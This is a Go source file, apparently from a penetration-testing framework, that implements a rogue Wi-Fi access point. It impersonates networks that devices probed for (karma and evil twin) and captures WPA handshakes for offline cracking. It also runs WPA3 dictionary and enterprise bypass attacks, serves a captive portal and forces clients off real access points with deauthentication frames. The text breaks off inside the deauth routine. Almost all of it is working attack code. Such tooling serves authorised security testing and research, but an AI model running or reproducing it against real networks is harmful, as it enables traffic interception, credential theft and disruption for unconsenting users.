//go:build linux

package wifi

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"sort"
	"strings"
	"time"

	"github.com/bettercap/bettercap/v2/core"
	"github.com/bettercap/bettercap/v2/modules/wifi/rogue"
	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"
	"github.com/bettercap/bettercap/v2/session"

	"github.com/gopacket/gopacket"
)

func rogueSupported() bool { return true }

func (mod *WiFiModule) radioChannel() int {
	if current, ok := mod.State.Load("channel"); ok {
		if ch, ok := current.(int); ok && ch > 0 {
			return ch
		}
	}
	return 0
}

func (mod *WiFiModule) startRogue() error {
	if mod.Running() {
		return errRecon
	} else if mod.bruteforce.running.Load() {
		return errAlreadyRunning
	} else if mod.rogue.running.Load() {
		return session.ErrAlreadyStarted(mod.Name())
	}

	// ----------------------------------------------------------------------
	// phase 1: parse and validate the complete configuration before any
	// interface is touched, so a bad parameter can not leave half-set state
	// ----------------------------------------------------------------------
	var ssid, enc, bssidStr, subnet, password, pool, poolCreds, dhcpRoutes string
	var filterSSID, filterSSIDMode, filterMAC, filterMACMode string
	var entCert, entKey, entCN, upstream, saeWordlist, ackShadow, shadowSSID string
	var ppOIs, ppRealms, ppDomains, ppMCCMNC string
	var captivePortal, captivePortalAPI string
	var err error
	var karma, loud, hidden, dhcp, overlap, forward, forwardMcast, tlvBypass, essidStrip, wpa3TDI, oweTransition, passpoint bool
	var softDeauth, autosteer, modernPhy bool
	var channel int

	if err, ssid = mod.StringParam("wifi.rogue.ssid"); err != nil {
		return err
	} else if err, enc = mod.StringParam("wifi.rogue.encryption"); err != nil {
		return err
	} else if err, password = mod.StringParam("wifi.rogue.password"); err != nil {
		return err
	} else if err, pool = mod.StringParam("wifi.rogue.pool"); err != nil {
		return err
	} else if err, poolCreds = mod.StringParam("wifi.rogue.pool.creds"); err != nil {
		return err
	} else if err, essidStrip = mod.BoolParam("wifi.rogue.essid_strip"); err != nil {
		return err
	} else if err, filterSSID = mod.StringParam("wifi.rogue.filter.ssid"); err != nil {
		return err
	} else if err, filterSSIDMode = mod.StringParam("wifi.rogue.filter.ssid.mode"); err != nil {
		return err
	} else if err, filterMAC = mod.StringParam("wifi.rogue.filter.mac"); err != nil {
		return err
	} else if err, filterMACMode = mod.StringParam("wifi.rogue.filter.mac.mode"); err != nil {
		return err
	} else if err, bssidStr = mod.StringParam("wifi.rogue.bssid"); err != nil {
		return err
	} else if err, channel = mod.IntParam("wifi.rogue.channel"); err != nil {
		return err
	} else if err, karma = mod.BoolParam("wifi.rogue.karma"); err != nil {
		return err
	} else if err, loud = mod.BoolParam("wifi.rogue.loud"); err != nil {
		return err
	} else if err, hidden = mod.BoolParam("wifi.rogue.hidden"); err != nil {
		return err
	} else if err, dhcp = mod.BoolParam("wifi.rogue.dhcp"); err != nil {
		return err
	} else if err, subnet = mod.StringParam("wifi.rogue.subnet"); err != nil {
		return err
	} else if err, overlap = mod.BoolParam("wifi.rogue.route_overlap"); err != nil {
		return err
	} else if err, dhcpRoutes = mod.StringParam("wifi.rogue.dhcp.routes"); err != nil {
		return err
	} else if err, forward = mod.BoolParam("wifi.rogue.forward"); err != nil {
		return err
	} else if err, forwardMcast = mod.BoolParam("wifi.rogue.forward_mcast"); err != nil {
		return err
	} else if err, entCert = mod.StringParam("wifi.rogue.enterprise.cert"); err != nil {
		return err
	} else if err, entKey = mod.StringParam("wifi.rogue.enterprise.key"); err != nil {
		return err
	} else if err, entCN = mod.StringParam("wifi.rogue.enterprise.cn"); err != nil {
		return err
	} else if err, tlvBypass = mod.BoolParam("wifi.rogue.enterprise.tlv_bypass"); err != nil {
		return err
	} else if err, wpa3TDI = mod.BoolParam("wifi.rogue.wpa3.tdi"); err != nil {
		return err
	} else if err, saeWordlist = mod.StringParam("wifi.rogue.wpa3.wordlist"); err != nil {
		return err
	} else if err, softDeauth = mod.BoolParam("wifi.rogue.soft_deauth"); err != nil {
		return err
	} else if err, autosteer = mod.BoolParam("wifi.rogue.autosteer"); err != nil {
		return err
	} else if err, modernPhy = mod.BoolParam("wifi.rogue.modern_phy"); err != nil {
		return err
	} else if err, oweTransition = mod.BoolParam("wifi.rogue.owe_transition"); err != nil {
		return err
	} else if err, upstream = mod.StringParam("wifi.rogue.upstream"); err != nil {
		return err
	} else if err, passpoint = mod.BoolParam("wifi.rogue.passpoint"); err != nil {
		return err
	} else if err, ppOIs = mod.StringParam("wifi.rogue.passpoint.ois"); err != nil {
		return err
	} else if err, ppRealms = mod.StringParam("wifi.rogue.passpoint.realms"); err != nil {
		return err
	} else if err, ppDomains = mod.StringParam("wifi.rogue.passpoint.domains"); err != nil {
		return err
	} else if err, ppMCCMNC = mod.StringParam("wifi.rogue.passpoint.mccmnc"); err != nil {
		return err
	} else if err, ackShadow = mod.StringParam("wifi.rogue.ack_shadow"); err != nil {
		return err
	} else if err, shadowSSID = mod.StringParam("wifi.rogue.shadow_ssid"); err != nil {
		return err
	} else if err, captivePortal = mod.StringParam("wifi.rogue.captive_portal"); err != nil {
		return err
	} else if err, captivePortalAPI = mod.StringParam("wifi.rogue.captive_portal_api"); err != nil {
		return err
	}

	// a captive portal needs the DHCP server to point clients at us and must
	// be an existing directory
	if captivePortal != "" {
		if !dhcp {
			return fmt.Errorf("wifi.rogue.captive_portal requires wifi.rogue.dhcp on")
		}
		if st, serr := os.Stat(captivePortal); serr != nil || !st.IsDir() {
			return fmt.Errorf("wifi.rogue.captive_portal %s is not a directory", captivePortal)
		}
	}

	if captivePortalAPI != "" {
		if !dhcp {
			return fmt.Errorf("wifi.rogue.captive_portal_api requires wifi.rogue.dhcp on")
		}
		if len(captivePortalAPI) > 255 {
			return fmt.Errorf("wifi.rogue.captive_portal_api exceeds DHCP option 114 limit of 255 bytes")
		}
	}

	// an explicit upstream interface must exist
	if upstream != "" {
		if iface, ierr := network.FindInterface(upstream); ierr != nil || iface == nil {
			return fmt.Errorf("could not find upstream interface %s", upstream)
		}
	}

	encMode := rogue.EncryptionOpen
	if enc == "wpa2" {
		encMode = rogue.EncryptionWPA2
	} else if enc == "enterprise" {
		encMode = rogue.EncryptionWPA2Enterprise
	} else if enc == "wpa3" {
		encMode = rogue.EncryptionWPA3
	} else if enc == "wpa3-only" {
		encMode = rogue.EncryptionWPA3Only
	} else if enc == "owe" {
		encMode = rogue.EncryptionOWE
	}

	var customBSSID net.HardwareAddr
	if bssidStr != "" {
		if customBSSID, err = net.ParseMAC(network.NormalizeMac(bssidStr)); err != nil {
			return fmt.Errorf("could not parse bssid %s: %v", bssidStr, err)
		}
	}

	var poolList []string
	for _, pooled := range strings.Split(pool, ",") {
		if pooled = strings.TrimSpace(pooled); pooled != "" {
			poolList = append(poolList, pooled)
		}
	}

	poolCredsMap := map[string]string{}
	for _, entry := range strings.Split(poolCreds, ",") {
		if entry = strings.TrimSpace(entry); entry == "" {
			continue
		}
		parts := strings.SplitN(entry, ":", 2)
		if len(parts) != 2 || parts[0] == "" || parts[1] == "" {
			return fmt.Errorf("invalid wifi.rogue.pool.creds entry %q (expected ssid:password)", entry)
		}
		poolCredsMap[parts[0]] = parts[1]
	}
	// credentialed SSIDs are impersonated too: make sure they are in the pool
	for credSSID := range poolCredsMap {
		found := false
		for _, pooled := range poolList {
			if pooled == credSSID {
				found = true
				break
			}
		}
		if !found {
			poolList = append(poolList, credSSID)
		}
	}

	// passpoint: roaming consortium OIs as 3-5 byte hex strings, MCC+MNC as
	// 5-6 digits (validated before any mutation)
	var passpointOIs [][]byte
	for _, oiStr := range strings.Split(ppOIs, ",") {
		if oiStr = strings.TrimSpace(oiStr); oiStr == "" {
			continue
		}
		oi, derr := hex.DecodeString(oiStr)
		if derr != nil || len(oi) < 3 || len(oi) > 5 {
			return fmt.Errorf("invalid wifi.rogue.passpoint.ois entry %q (expected 3-5 bytes hex)", oiStr)
		}
		passpointOIs = append(passpointOIs, oi)
	}
	var passpointRealms, passpointDomains []string
	for _, realm := range strings.Split(ppRealms, ",") {
		if realm = strings.TrimSpace(realm); realm != "" {
			passpointRealms = append(passpointRealms, realm)
		}
	}
	for _, domain := range strings.Split(ppDomains, ",") {
		if domain = strings.TrimSpace(domain); domain != "" {
			passpointDomains = append(passpointDomains, domain)
		}
	}
	if ppMCCMNC != "" {
		if len(ppMCCMNC) < 5 || len(ppMCCMNC) > 6 {
			return fmt.Errorf("invalid wifi.rogue.passpoint.mccmnc %q (expected 5 or 6 digits)", ppMCCMNC)
		}
		for _, c := range ppMCCMNC {
			if c < '0' || c > '9' {
				return fmt.Errorf("invalid wifi.rogue.passpoint.mccmnc %q (expected 5 or 6 digits)", ppMCCMNC)
			}
		}
	}

	// the SAE online-dictionary wordlist (loaded before any mutation)
	var saePasswords []string
	if saeWordlist != "" {
		contents, rerr := os.ReadFile(saeWordlist)
		if rerr != nil {
			return fmt.Errorf("could not read wifi.rogue.wpa3.wordlist %s: %v", saeWordlist, rerr)
		}
		for _, line := range strings.Split(string(contents), "\n") {
			if line = strings.TrimRight(line, "\r"); line != "" {
				saePasswords = append(saePasswords, line)
			}
		}
		if len(saePasswords) == 0 {
			return fmt.Errorf("wifi.rogue.wpa3.wordlist %s is empty", saeWordlist)
		}
	}

	// the data path serves open networks and encrypted ones with key material
	// we end up knowing: WPA2/WPA3 with a known password, credentialed pool
	// SSIDs, enterprise when the TLV bypass completes the handshake with
	// tunnel-derived keys; with karma on, learned-open SSIDs get associated
	// regardless of the base posture, so they need it too
	dataPath := encMode == rogue.EncryptionOpen ||
		(encMode == rogue.EncryptionWPA2 && password != "") ||
		(encMode >= rogue.EncryptionWPA3 && encMode <= rogue.EncryptionWPA3Only && password != "") ||
		encMode == rogue.EncryptionOWE ||
		(encMode == rogue.EncryptionWPA2Enterprise && tlvBypass) ||
		len(poolCredsMap) > 0 ||
		karma
	// operator-defined classless static routes (validated before any mutation)
	var routesList []*net.IPNet
	for _, cidr := range strings.Split(dhcpRoutes, ",") {
		if cidr = strings.TrimSpace(cidr); cidr == "" {
			continue
		}
		if _, route, rerr := net.ParseCIDR(cidr); rerr != nil {
			return fmt.Errorf("could not parse wifi.rogue.dhcp.routes entry %s: %v", cidr, rerr)
		} else {
			routesList = append(routesList, route)
		}
	}

	var gwIP net.IP
	var subnetNet *net.IPNet
	var dhcpCfg *rogue.DHCPConfig
	if dataPath {
		if _, subnetNet, err = net.ParseCIDR(subnet); err != nil {
			return fmt.Errorf("could not parse subnet %s: %v", subnet, err)
		}
		gwIP = dupIP(subnetNet.IP)
		gwIP[3]++

		if dhcp {
			poolStart := dupIP(gwIP)
			poolStart[3] += 99
			poolEnd := dupIP(gwIP)
			poolEnd[3] += 199
			dhcpCfg = &rogue.DHCPConfig{
				Gateway:       gwIP,
				Subnet:        subnetNet.Mask,
				PoolStart:     poolStart,
				PoolEnd:       poolEnd,
				RouteOverlap:  overlap,
				Routes:        routesList,
				CaptivePortal: captivePortalAPI,
			}
			if forward {
				// when forwarding, nothing answers DNS on the gateway: give
				// clients a public resolver, NATed like the rest. With a
				// captive portal, clients must resolve through us instead, or
				// the platform checks would never reach the portal page.
				if captivePortal == "" {
					dhcpCfg.DNS = net.ParseIP("8.8.8.8")
				}
			}
		}
	}

	// ----------------------------------------------------------------------
	// phase 2: mutations — from here on any failure rolls everything back
	// ----------------------------------------------------------------------
	mod.rogue.resetFindings()
	mod.rogue.running.Store(true)
	mod.rogue.forwardMcast = forwardMcast
	rollback := true
	defer func() {
		if rollback {
			mod.rogueCleanup()
		}
	}()

	// resolve the interface early and normalize it: Configure must find it
	// already in monitor mode, otherwise libpcap creates its own monitor
	// vif which would pin the phy channel. Userland USB radios (usbN) have no
	// OS interface to prepare: Configure claims and starts them directly.
	if err, ifName := mod.StringParam("wifi.interface"); err != nil {
		return err
	} else {
		if ifName == "" {
			ifName = mod.Session.Interface.Name()
		}
		if !network.IsUserlandSpec(ifName) {
			mod.unmanageNetworkManager(ifName)

			// clients of the rogue AP need their frames ACKed at the PHY level:
			// prefer a native active monitor interface when the phy supports it
			if phy := network.InterfacePhy(ifName); network.SupportsActiveMonitor(phy) {
				mod.Info("creating active monitor interface ...")
				if vif, verr := mod.setupActiveMonitor(phy); verr != nil {
					mod.Warning("could not create an active monitor interface: %v", verr)
				} else {
					// remember what the vif replaces: cleanup restores it, or the
					// next start would target the now-deleted interface
					mod.rogue.origIfaceName = ifName
					mod.rogue.origIface = mod.iface
					mod.Session.Env.Set("wifi.interface", vif)
					mod.activeMon = true
				}
			}

			if out, _ := core.Exec("iw", []string{"dev", ifName, "info"}); !mod.activeMon && !strings.Contains(out, "type monitor") {
				if err := network.ForceMonitorMode(ifName); err != nil {
					return fmt.Errorf("could not set %s in monitor mode: %v", ifName, err)
				}
			}
		}
	}

	// low read timeout: probe responses must go out while the scanning
	// client is still dwelling on our channel
	mod.pcapTimeout = 10 * time.Millisecond
	if err := mod.Configure(); err != nil {
		return err
	}

	// raise the interface MTU to the 802.11 max: at the default 1500, full
	// size IP packets can not be injected (radiotap + 802.11 + LLC overhead
	// pushes them over) and get dropped with EMSGSIZE
	if !network.IsUserlandSpec(mod.iface.Name()) {
		mod.execLog("ip", "link", "set", "dev", mod.iface.Name(), "mtu", "2304")
	}

	// without active monitor support, a shadow interface provides the
	// hardware ACKs for client frames (same trick as wifi.bruteforce): the
	// IBSS variant works on more drivers, the AP one emits only
	// infrastructure frames (iOS firmwares reset on ad-hoc frames coming
	// from their own AP's MAC, so they need this one). Userland USB radios
	// have no kernel vif to create a shadow on.
	if network.IsUserlandSpec(mod.iface.Name()) {
		mod.Debug("userland radio: skipping kernel ack shadow interface")
	} else if !mod.activeMon {
		mod.shadowSSID = shadowSSID
		switch ackShadow {
		case "none":
			mod.Warning("ack shadow disabled: clients that require acknowledged frames may fail to associate")
		case "ap":
			if err := mod.setupAPShadow(); err != nil {
				mod.Warning("could not create the AP shadow interface: %v", err)
				mod.Warning("clients that require acknowledged frames may fail to associate")
				mod.teardownAPShadow()
			} else {
				mod.apShadow = true
			}
		default:
			if err := mod.setupIBSSShadow(); err != nil {
				mod.Warning("could not create the IBSS shadow interface: %v", err)
				mod.Warning("clients that require acknowledged frames may fail to associate")
				// remove a possibly half-configured shadow, it would hold the
				// phy without a channel and break monitor mode channel setting
				mod.teardownIBSSShadow()
			} else {
				mod.ibssShadow = true
			}
		}
	}

	bssid := mod.iface.HW
	if len(bssid) != 6 || bssid.String() == "00:00:00:00:00:00" {
		// monitor virtual interfaces have no MAC address of their own:
		// fall back to a locally administered one or the rogue could not
		// derive its BSSID (and the TAP its address) at all
		bssid = make(net.HardwareAddr, 6)
		bssid[0] = 0x02
		if _, err := rand.Read(bssid[1:]); err != nil {
			return fmt.Errorf("could not generate a fallback BSSID: %v", err)
		}
		mod.Debug("interface %s has no MAC address, using fallback BSSID %s", mod.iface.Name(), bssid)
	}
	if customBSSID != nil {
		bssid = customBSSID
		// a custom BSSID must be the shadow's MAC, or client frames addressed
		// to it would not be acknowledged by the hardware
		if mod.ibssShadow {
			mod.execLog("ip", "link", "set", ibssShadowName, "down")
			if out, err := core.Exec("ip", []string{"link", "set", ibssShadowName, "address", bssid.String()}); err != nil {
				return fmt.Errorf("could not set the IBSS shadow MAC to %s: ip: out=%s err=%v", bssid, out, err)
			}
			mod.execLog("ip", "link", "set", ibssShadowName, "up")
			if err := mod.alignInterfaceWithShadow(bssid); err != nil {
				return err
			}
		} else if mod.apShadow {
			mod.execLog("ip", "link", "set", apShadowName, "down")
			if out, err := core.Exec("ip", []string{"link", "set", apShadowName, "address", bssid.String()}); err != nil {
				return fmt.Errorf("could not set the AP shadow MAC to %s: ip: out=%s err=%v", bssid, out, err)
			}
			mod.execLog("ip", "link", "set", apShadowName, "up")
			if err := mod.alignInterfaceWithShadow(bssid); err != nil {
				return err
			}
		}
	}

	if channel == 0 {
		if network.IsUserlandSpec(mod.iface.Name()) {
			channel = mod.radioChannel()
		} else {
			channel = network.GetInterfaceLiveChannel(mod.iface.Name())
		}
		if channel <= 0 {
			channel = 1
		}
	}

	if mod.ibssShadow {
		// the join moves the phy to the target channel; no fixed cell BSSID:
		// it must not collide with the AP's one or clients will merge the two
		// BSS entries and fail to associate
		if err := mod.joinIBSSShadow(channel, nil); err != nil {
			mod.Warning("could not join the IBSS shadow on channel %d: %v", channel, err)
			// fall back to a plain monitor interface: picky clients will
			// fail to associate, tolerant ones will still work
			mod.teardownIBSSShadow()
			mod.ibssShadow = false
		}
	} else if mod.apShadow {
		// the kernel AP pins the phy to the channel once started
		if err := mod.startAPShadow(channel); err != nil {
			mod.Warning("could not start the AP shadow on channel %d: %v", channel, err)
			mod.teardownAPShadow()
			mod.apShadow = false
		}
	}
	if !mod.ibssShadow && !mod.apShadow {
		// pin the phy to the channel, so beacons and RX agree on it
		if mod.radio != nil {
			if err := mod.radio.SetChannel(channel); err != nil {
				return fmt.Errorf("could not set %s to channel %d: %v", mod.iface.Name(), channel, err)
			}
			mod.State.Store("channel", channel)
		} else if err := network.SetInterfaceChannel(mod.iface.Name(), channel); err != nil {
			return fmt.Errorf("could not set %s to channel %d: %v", mod.iface.Name(), channel, err)
		}
	}

	if dataPath {
		if err := mod.rogueSetupTAP(gwIP, subnetNet, forward, upstream, bssid); err != nil {
			return err
		}
		if !forward && dhcp {
			// no internet upstream: answer the platform connectivity probes
			// ourselves, or clients disassociate / poison auto-join for the
			// SSID (Android) or drain traffic to cellular (iOS Wi-Fi Assist)
			if keeper, kerr := startRogueKeeper(gwIP, captivePortal, forward, mod.Info); kerr != nil {
				mod.Warning("could not start the captive-probe keeper: %v", kerr)
			} else {
				mod.rogue.keeper = keeper
			}
		} else if dhcp && captivePortal != "" {
			// a captive portal is served even with an upstream: the keeper's
			// DNS relays non-portal domains to the system resolver, so real
			// browsing keeps working through the NAT
			if keeper, kerr := startRogueKeeper(gwIP, captivePortal, forward, mod.Info); kerr != nil {
				mod.Warning("could not start the captive portal: %v", kerr)
			} else {
				mod.rogue.keeper = keeper
			}
		}
	}

	// ----------------------------------------------------------------------
	// phase 3: fallible setup complete — start the readers and the AP
	// ----------------------------------------------------------------------
	mod.rawRx = make(chan gopacket.Packet, 1024)
	mod.rawTransport = &rawTransport{mod: mod, rx: mod.rawRx}
	mod.startRawReader(mod.rogue.running.Load)

	cfg := rogue.Config{
		SSID:             ssid,
		BSSID:            bssid,
		Channel:          channel,
		Encryption:       encMode,
		Karma:            karma,
		Loud:             loud,
		Hidden:           hidden,
		Password:         password,
		CertFile:         entCert,
		KeyFile:          entKey,
		CertCN:           entCN,
		TLVBypass:        tlvBypass,
		WPA3TDI:          wpa3TDI,
		SAEPasswords:     saePasswords,
		SoftDeauth:       softDeauth,
		ModernPhy:        modernPhy,
		OWETransition:    oweTransition && encMode == rogue.EncryptionOpen,
		Pool:             poolList,
		PoolCreds:        poolCredsMap,
		ESSIDStrip:       essidStrip,
		Passpoint:        passpoint,
		PasspointOIs:     passpointOIs,
		PasspointRealms:  passpointRealms,
		PasspointDomains: passpointDomains,
		PasspointMCCMNC:  ppMCCMNC,
		Filter:           rogue.NewFilter(filterSSID, filterSSIDMode == "allow", filterMAC, filterMACMode == "allow"),
		Log:              mod.Debug,
		OnAssociation:    mod.rogueOnAssociation,
		OnHandshake:      mod.rogueOnHandshake,
		OnLease:          mod.rogueOnLease,
		OnCred:           mod.rogueOnCred,
		OnIdentity:       mod.rogueOnIdentity,
		OnBypass:         mod.rogueOnBypass,
		OnWPA3:           mod.rogueOnWPA3,
		OnPasspointQuery: mod.rogueOnPasspointQuery,
		DHCP:             dhcpCfg,
	}

	if dataPath {
		cfg.OnClientData = func(client net.HardwareAddr, eth []byte) {
			if mod.rogue.tap != nil {
				if _, err := mod.rogue.tap.Write(eth); err != nil {
					mod.Debug("could not write to TAP: %v", err)
				}
			}
		}
	}

	ap := rogue.New(cfg, mod.rawTransport)
	mod.rogue.setAP(ap)

	active := rogueActiveConfig{
		SSID:          ap.BaseSSID(),
		BSSID:         bssid.String(),
		Channel:       channel,
		Encryption:    cfg.Encryption.String(),
		Karma:         karma,
		Loud:          loud,
		Hidden:        hidden,
		DHCP:          dhcpCfg != nil,
		Forward:       forward && mod.rogue.nat,
		NAT:           mod.rogue.nat,
		Upstream:      upstream,
		CaptivePortal: captivePortal,
		StartedAt:     time.Now(),
	}
	// report the interface the operator selected, not the temporary active
	// monitor vif created above (if any)
	if mod.rogue.origIfaceName != "" {
		active.Interface = mod.rogue.origIfaceName
	} else if mod.iface != nil {
		active.Interface = mod.iface.Name()
	}
	if subnetNet != nil {
		active.Subnet = subnetNet.String()
	}
	if !mod.rogue.nat {
		active.Upstream = ""
	}
	mod.rogue.setActive(active)

	// seed the impersonation pool with the manually configured SSIDs
	for _, pooled := range cfg.Pool {
		ap.SeedSSID(pooled)
	}

	// seed the learned security postures from the recon database: karma
	// answers carry the security the real network uses, so its clients
	// proceed instead of ignoring a mismatched impersonation
	for _, known := range mod.Session.WiFi.List() {
		if known.IsOpen() {
			ap.LearnSecurity(known.ESSID(), rogue.EncryptionOpen)
		} else {
			ap.LearnSecurity(known.ESSID(), rogue.EncryptionWPA2)
		}
	}

	// seed the impersonation pool with the SSIDs stations probed for during
	// recon: clients that stay quiet while the rogue runs still get their
	// saved networks impersonated
	probedSSIDs := mod.Session.WiFi.ProbedSSIDs()
	for _, probed := range probedSSIDs {
		ap.SeedSSID(probed)
	}
	if len(probedSSIDs) > 0 {
		mod.Debug("seeded %d SSIDs from recon probe history", len(probedSSIDs))
	}

	ap.Start()

	if mod.rogue.tap != nil {
		mod.rogueStartTAPReader()
	}

	if autosteer {
		// deauth clients of the real APs we impersonate, so they land on us
		mod.rogue.autosteerTargets = map[string]bool{}
		if ssid != "" {
			mod.rogue.autosteerTargets[ssid] = true
		}
		for _, pooled := range poolList {
			mod.rogue.autosteerTargets[pooled] = true
		}
		targets := make([]string, 0, len(mod.rogue.autosteerTargets))
		for t := range mod.rogue.autosteerTargets {
			targets = append(targets, t)
		}
		sort.Strings(targets)
		mod.Info("autosteer targets: %s", strings.Join(targets, ", "))
		go mod.rogueAutosteerLoop()
	}

	displaySSID := ssid
	if displaySSID == "" {
		displaySSID = "<no base ssid>"
	}
	mod.Info("rogue AP running as %s (%s) on channel %d (%s, karma:%v loud:%v)",
		displaySSID, bssid, channel, cfg.Encryption, karma, loud)

	if err := mod.SetRunning(true, nil); err != nil {
		return err
	}
	rollback = false
	return nil
}

func dupIP(ip net.IP) net.IP {
	out := make(net.IP, 4)
	copy(out, ip.To4())
	return out
}

func (mod *WiFiModule) rogueSetupTAP(gw net.IP, subnet *net.IPNet, forward bool, upstream string, bssid net.HardwareAddr) error {
	// remove leftovers of a previous run, failure is expected if there are none
	mod.execLog("ip", "link", "del", rogueTapName)

	tap, err := network.CreateTAP(rogueTapName)
	if err != nil {
		return err
	}
	mod.rogue.tap = tap

	// the TAP wears the rogue BSSID as its MAC: clients learn it as their
	// gateway from our ARP answers, so the host stack must accept frames
	// addressed to it
	if out, err := core.Exec("ip", []string{"link", "set", "dev", rogueTapName, "address", bssid.String()}); err != nil {
		return fmt.Errorf("could not set TAP MAC: %v (out=%s)", err, out)
	}

	ones, _ := subnet.Mask.Size()
	if out, err := core.Exec("ip", []string{"addr", "add", fmt.Sprintf("%s/%d", gw, ones), "dev", rogueTapName}); err != nil {
		return fmt.Errorf("could not set TAP address: %v (out=%s)", err, out)
	}
	if out, err := core.Exec("ip", []string{"link", "set", rogueTapName, "up"}); err != nil {
		return fmt.Errorf("could not bring TAP up: %v (out=%s)", err, out)
	}

	if forward {
		if out, err := core.Exec("sysctl", []string{"-w", "net.ipv4.ip_forward=1"}); err != nil {
			mod.Warning("could not enable ip forwarding: %v (out=%s)", err, out)
		} else {
			// add the rules only if missing, so leftovers of killed runs do
			// not accumulate; FORWARD is inserted on top because docker
			// hosts set the chain policy to DROP. When an upstream interface
			// is given, the rules are bound to it; otherwise any routed
			// interface masquerades the rogue subnet.
			rules := [][]string{
				{"-A", "POSTROUTING", "-t", "nat", "-s", subnet.String(), "-j", "MASQUERADE"},
				{"-I", "FORWARD", "-s", subnet.String(), "-j", "ACCEPT"},
				{"-I", "FORWARD", "-d", subnet.String(), "-m", "conntrack", "--ctstate", "ESTABLISHED,RELATED", "-j", "ACCEPT"},
			}
			if upstream != "" {
				rules = [][]string{
					{"-A", "POSTROUTING", "-t", "nat", "-s", subnet.String(), "-o", upstream, "-j", "MASQUERADE"},
					{"-I", "FORWARD", "-s", subnet.String(), "-o", upstream, "-j", "ACCEPT"},
					{"-I", "FORWARD", "-d", subnet.String(), "-i", upstream, "-m", "conntrack", "--ctstate", "ESTABLISHED,RELATED", "-j", "ACCEPT"},
				}
			}
			for _, rule := range rules {
				check := append([]string{"-C"}, rule[1:]...)
				if _, err := core.Exec("iptables", check); err == nil {
					continue
				} else if out, err := core.Exec("iptables", rule); err != nil {
					mod.Warning("could not add iptables rule %v: %v (out=%s)", rule, err, out)
				}
			}
			mod.rogue.nat = true
			mod.rogue.upstream = upstream
			mod.rogueSubnet = subnet.String()
		}
	}

	// TAP reader: ethernet from the host stack to the clients, started by
	// startRogue only after every fallible setup step succeeded
	return nil
}

func (mod *WiFiModule) rogueStartTAPReader() {
	mod.reads.Add(1)
	go func() {
		defer mod.reads.Done()
		buf := make([]byte, 2048)
		for mod.rogue.running.Load() {
			n, err := mod.rogue.tap.Read(buf)
			if err != nil {
				return
			}
			eth := make([]byte, n)
			copy(eth, buf[:n])
			if len(eth) >= 14 && mod.rogue.ap != nil && mod.rogue.ap.SendToClient() != nil {
				dst := net.HardwareAddr(eth[0:6])
				// optionally drop broadcast/multicast from the host stack
				// (mDNS, RAs, discovery chatter): a junk stream to every
				// client stresses fragile firmware state machines
				if !mod.rogue.forwardMcast && dst[0]&0x01 != 0 {
					continue
				}
				mod.rogue.ap.SendToClient()(dst, eth)
			}
		}
	}()
}

func (mod *WiFiModule) rogueOnAssociation(client net.HardwareAddr, ssid string) {
	bssid := mod.rogue.ap.BSSID().String()
	freq := network.Dot11Chan2Freq(mod.rogue.ap.Channel())

	// register quietly: our impersonated networks are attack artifacts, the
	// ap.new/client.new events would just be noise
	ap, isNew := mod.Session.WiFi.AddQuiet(ssid, bssid, freq, 0)
	if isNew {
		ap.SetEncryption(mod.rogue.ap.Encryption(), "", "PSK")
	}
	station, _ := ap.AddClientIfNew(client.String(), freq, 0)

	// a randomized MAC defeats the OUI vendor lookup: backfill it from the
	// association-IE fingerprint when that identifies the vendor family
	if station != nil && station.Snapshot().Vendor == "" {
		switch mod.rogue.ap.FamilyFor(client) {
		case "apple":
			station.SetVendor("Apple (association-IE fingerprint)")
		}
	}

	mod.Info("rogue: %s associated to %s", client.String(), ssid)
	mod.Session.Events.Add("wifi.rogue.client.assoc", RogueAssocEvent{
		Client: client.String(),
		SSID:   ssid,
		AP:     bssid,
	})
}

func (mod *WiFiModule) rogueOnHandshake(client net.HardwareAddr, m1, m2 gopacket.Packet) {
	bssid := mod.rogue.ap.BSSID().String()
	freq := network.Dot11Chan2Freq(mod.rogue.ap.Channel())

	ap, _ := mod.Session.WiFi.AddQuiet(mod.rogue.ap.SSIDFor(client), bssid, freq, 0)
	station, _ := ap.AddClientIfNew(client.String(), freq, 0)
	handshake := station.Handshake()

	// include our beacon so the capture has everything hashcat needs
	if ap.Handshake().Beacon() == nil {
		if err, raw := packets.NewDot11Beacon(packets.Dot11ApConfig{
			SSID:       mod.rogue.ap.SSIDFor(client),
			BSSID:      mod.rogue.ap.BSSID(),
			Channel:    mod.rogue.ap.Channel(),
			Encryption: true,
		}, 0); err == nil {
			handshake.AddExtra(rogue.WithCaptureInfo(raw))
		}
	}

	handshake.AddFrame(0, m1)
	handshake.AddFrame(1, m2)

	fileName := mod.getHandshakeFileFor(ap)
	if fileName != "" {
		if err := mod.saveHandshakes(fileName, mod.handle.LinkType()); err != nil {
			mod.Error("error while saving handshake frames to %s: %s", fileName, err)
		}
	}

	ev := HandshakeEvent{
		File:    fileName,
		AP:      bssid,
		Station: client.String(),
		Half:    true,
	}
	mod.Session.Events.Add("wifi.client.handshake", ev)
	mod.rogue.addHandshake(ev)
}

// rogueDeauth kicks a client off its access point with a burst of
// deauthentication frames in both directions, to make it roam to the rogue
// AP. The rogue must be running on the AP's channel. The AP is looked up in
// the collected stations unless given explicitly.
func (mod *WiFiModule) rogueDeauth(clientMac string, apMac string) error {
	if !mod.rogue.running.Load() || mod.rawTransport == nil {
		return errNotRunning
	}

	client, err := net.ParseMAC(network.NormalizeMac(clientMac))
	if err != nil {
		return fmt.Errorf("could not parse client MAC %s: %v", clientMac, err)
	}

	var apBSSID net.HardwareAddr
	if apMac != "" {
		if apBSSID, err = net.ParseMAC(network.NormalizeMac(apMac)); err != nil {
			return fmt.Errorf("could not parse access point MAC %s: %v", apMac, err)
		}
	} else {
		// find the access point this client is associated to
		for _, ap := range mod.Session.WiFi.List() {
			if _, found := ap.Get(client.String()); found {
				if apBSSID, err = net.ParseMAC(ap.BSSID()); err != nil {
					return fmt.Errorf("could not parse access point MAC %s: %v", ap.BSSID(), err)
				}
				break
			}
		}
		if apBSSID == nil {
			return fmt.Errorf("client %s is not associated to any known access point", clientMac)
		}
	}

	mod.Info("deauthenticating %s from %s ...", client, apBSSID)
	// the reason code decides what the client does next: 4/6/7 make
	// wpa_supplicant rejoin the same BSSID without scanning (we never get a
	// shot), 8 makes ESP32 stop auto-reconnecting; 3 triggers a rescan and is
	// reconnectable everywhere
	err, reasonStr := mod.IntParam("wifi.rogue.deauth.reason")
	if err != nil {
		return err
	}
	reason := uint16(reasonStr)
	for i := 0; i < 8; i++ {
		// from the AP to the client
